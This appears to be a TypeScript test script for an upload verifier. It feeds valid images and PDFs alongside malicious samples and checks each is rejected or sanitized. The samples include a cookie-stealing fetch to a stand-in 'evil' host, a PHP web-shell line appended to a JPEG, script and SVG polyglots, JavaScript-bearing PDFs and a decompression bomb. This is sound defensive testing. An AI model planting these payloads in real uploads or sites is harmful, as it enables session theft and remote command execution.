import sharp from "sharp";
import { verifyUpload, sniffKind } from "../lib/upload-verify";

type Case = { name: string; buf: Buffer; declared: string; expectOk: boolean; note?: string };
let failed = 0;

async function main() {
  const png = await sharp({ create: { width: 64, height: 64, channels: 3, background: "#1a35d4" } }).png().toBuffer();
  const jpg = await sharp({ create: { width: 64, height: 64, channels: 3, background: "#1a35d4" } }).jpeg().toBuffer();
  const pdfOk = Buffer.from("%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n");
  const pdfJs = Buffer.from("%PDF-1.4\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n%%EOF\n");
  const pdfObfuscated = Buffer.from("%PDF-1.4\n1 0 obj\n<< /S /J#61vaScript /J#53 (x) >>\nendobj\n%%EOF\n");
  const pdfTruncated = Buffer.from("%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\n");
  const pdfEmbedded = Buffer.from("%PDF-1.4\n<< /EmbeddedFile /Type >>\n%%EOF\n");
  const html = Buffer.from("<html><script>fetch('//evil/'+document.cookie)</script></html>");
  const exe = Buffer.concat([Buffer.from("MZ"), Buffer.alloc(200, 0x90)]);
  const pngWithScript = Buffer.concat([png, Buffer.from("<script>alert(document.domain)</script>")]);
  const jpgWithPhp = Buffer.concat([jpg, Buffer.from("<?php system($_GET['c']); ?>")]);
  const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>');
  const huge = Buffer.alloc(6 * 1024 * 1024, 0xff); huge[0] = 0xff; huge[1] = 0xd8; huge[2] = 0xff;
  const truncatedPng = png.subarray(0, 40);
  // A PNG header that claims a gigantic canvas (decompression bomb)
  const bomb = Buffer.from(png); bomb.writeUInt32BE(60000, 16); bomb.writeUInt32BE(60000, 20);

  const cases: Case[] = [
    { name: "valid PNG", buf: png, declared: "image/png", expectOk: true },
    { name: "valid JPEG", buf: jpg, declared: "image/jpeg", expectOk: true },
    { name: "valid JPEG declared as image/jpg alias", buf: jpg, declared: "image/jpg", expectOk: true },
    { name: "valid PDF", buf: pdfOk, declared: "application/pdf", expectOk: true },
    { name: "PNG bytes declared as JPEG", buf: png, declared: "image/jpeg", expectOk: false },
    { name: "HTML declared as PNG", buf: html, declared: "image/png", expectOk: false },
    { name: "Windows executable declared as PNG", buf: exe, declared: "image/png", expectOk: false },
    { name: "SVG with onload declared as PNG", buf: svg, declared: "image/png", expectOk: false },
    { name: "PNG with appended <script> (polyglot)", buf: pngWithScript, declared: "image/png", expectOk: true, note: "accepted, but stored copy must be re-encoded WITHOUT the script" },
    { name: "JPEG with appended PHP (polyglot)", buf: jpgWithPhp, declared: "image/jpeg", expectOk: true, note: "accepted, but stored copy must be re-encoded WITHOUT the php" },
    { name: "PDF with /JavaScript + /OpenAction", buf: pdfJs, declared: "application/pdf", expectOk: false },
    { name: "PDF with obfuscated /J#61vaScript", buf: pdfObfuscated, declared: "application/pdf", expectOk: false },
    { name: "PDF with /EmbeddedFile", buf: pdfEmbedded, declared: "application/pdf", expectOk: false },
    { name: "truncated PDF (no %%EOF)", buf: pdfTruncated, declared: "application/pdf", expectOk: false },
    { name: "truncated PNG", buf: truncatedPng, declared: "image/png", expectOk: false },
    { name: "6 MB file over the 5 MB limit", buf: huge, declared: "image/jpeg", expectOk: false },
    { name: "PNG declaring a 60000x60000 canvas (bomb)", buf: bomb, declared: "image/png", expectOk: false },
    { name: "empty file", buf: Buffer.alloc(0), declared: "image/png", expectOk: false },
    { name: "PDF where only images are allowed", buf: pdfOk, declared: "application/pdf", expectOk: false, note: "images-only policy" },
  ];

  for (const c of cases) {
    const imagesOnly = c.note === "images-only policy";
    const r = await verifyUpload(c.buf, { allowed: imagesOnly ? ["jpeg", "png"] : ["jpeg", "png", "pdf"], maxBytes: 5 * 1024 * 1024, declaredMime: c.declared });
    let ok = r.ok === c.expectOk;
    let detail = r.ok ? `accepted (${r.kind}, sanitized=${r.sanitized})` : `rejected: ${r.reason}`;
    if (r.ok && c.note?.includes("re-encoded")) {
      const text = r.bytes.toString("latin1");
      const clean = !text.includes("<script") && !text.includes("<?php");
      ok = ok && clean;
      detail += clean ? " | payload REMOVED from stored copy" : " | PAYLOAD STILL PRESENT";
    }
    if (!ok) failed++;
    console.log(`${ok ? "PASS" : "FAIL"}  ${c.name.padEnd(50)} ${detail}`);
  }
  console.log("sniffKind(html) =", sniffKind(html), "| sniffKind(png) =", sniffKind(png));
  console.log(failed === 0 ? "\nAll upload verification checks passed." : `\n${failed} CHECK(S) FAILED`);
  process.exit(failed === 0 ? 0 : 1);
}
void main();
